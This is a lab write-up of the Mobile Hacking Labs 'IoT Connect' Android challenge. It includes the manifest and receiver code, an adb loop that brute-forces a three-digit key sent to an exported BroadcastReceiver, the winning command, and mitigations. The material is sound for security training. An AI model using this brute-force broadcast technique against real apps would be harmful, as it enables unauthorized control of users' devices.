---
title: "IoT Connect - Mobile Hacking Labs (Exported Receiver + Brute-forceable Key)"
published: 2026-01-13
description: "A full walkthrough of the Mobile Hacking Labs IoT Connect challenge: an exported BroadcastReceiver turns on every connected device when it receives a MASTER_ON intent with the right numeric key, and because the key is a short PIN validated client-side, any app can brute-force it over a thousand broadcasts."
image: "/img/certs/mhl/iot-connect.jpg"
tags: [android, mobile-hacking-lab, mhl, broadcast-receiver, exported-components, brute-force, ipc, reverse-engineering]
category: "mobile"
chain: ["Exported BroadcastReceiver", "MASTER_ON intent + key", "Brute-force the PIN", "All devices turned on"]
draft: false
---

## The challenge

IoT Connect is a Mobile Hacking Labs challenge about **inter-process communication**. The target app is `com.mobilehackinglab.iotconnect`, a smart-home controller, and the goal is to flip its **master switch** - the one that turns on every connected device - from an unprivileged app, without the user. The weakness is a `BroadcastReceiver` that is exported and gated only by a short key the app checks for itself.

Tools: **jadx-gui** for the static review, and **adb** to send the broadcast.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. `MasterReceiver` is registered **exported** and listens for a `MASTER_ON` action - which means any app on the device can send it that intent:

```xml
<receiver android:name=".MasterReceiver" android:exported="true">
  <intent-filter>
    <action android:name="com.mobilehackinglab.iotconnect.MASTER_ON"/>
  </intent-filter>
</receiver>
```

A BroadcastReceiver is a message endpoint. `exported="true"` with no permission means the message channel is open to everyone; the only question is what the receiver does with the message.

## Reading the receiver

`MasterReceiver.onReceive()` pulls an integer extra, `key`, validates it against an expected value, and - only on a match - calls `turnOnAllDevices()`:

```java
public void onReceive(Context context, Intent intent) {
    int key = intent.getIntExtra("key", -1);
    if (isValidKey(key)) {                 // validated locally, in the app
        turnOnAllDevices();                // the privileged action
    }
}
```

The validation lives entirely inside the app (the expected value is derived from material shipped in the APK), so it protects nothing from someone who can either reverse it or simply try every value - and the key space is tiny.

## The vulnerability

- `MasterReceiver` is **exported with no permission**, so any app can send it the `MASTER_ON` broadcast.
- The only gate is a **numeric `key`** checked **client-side**, and it is a short **PIN** (three digits).
- A three-digit key is 1,000 possibilities - trivially **brute-forceable**, and each guess is just one broadcast. No reversing of the key derivation is even required.

## Exploiting it

We do not need an app at all - `adb` can send the broadcast, standing in for "any installed app." Loop the key from `0` to `999`, sending the `MASTER_ON` intent with each value until the master switch flips:

```bash
for k in $(seq 0 999); do
  adb shell am broadcast \
    -a com.mobilehackinglab.iotconnect.MASTER_ON \
    -n com.mobilehackinglab.iotconnect/.MasterReceiver \
    --ei key "$k"
done
```

The receiver silently ignores every wrong key and fires `turnOnAllDevices()` on the correct one (in this build, `345`). So the exact command that wins is simply:

```bash
adb shell am broadcast \
  -a com.mobilehackinglab.iotconnect.MASTER_ON \
  -n com.mobilehackinglab.iotconnect/.MasterReceiver \
  --ei key 345
```

Every connected device turns on, driven by an unprivileged broadcast - no user interaction, no permission.

## Mitigations

- **Do not export the receiver** (`android:exported="false"`), or guard it with a `signature`-level permission so only the app's own components can trigger it.
- **Do not authenticate a privileged action with a short, client-checked key.** A three-digit PIN is brute-forceable in a second; anything validated entirely in the APK is not a secret.
- **Use explicit, in-process messaging** (`LocalBroadcastManager` or a direct call) for internal control actions, rather than a system-wide broadcast anyone can send.
- **Require real authorisation** for state-changing operations, tied to the caller's identity, not a magic number in an intent extra.
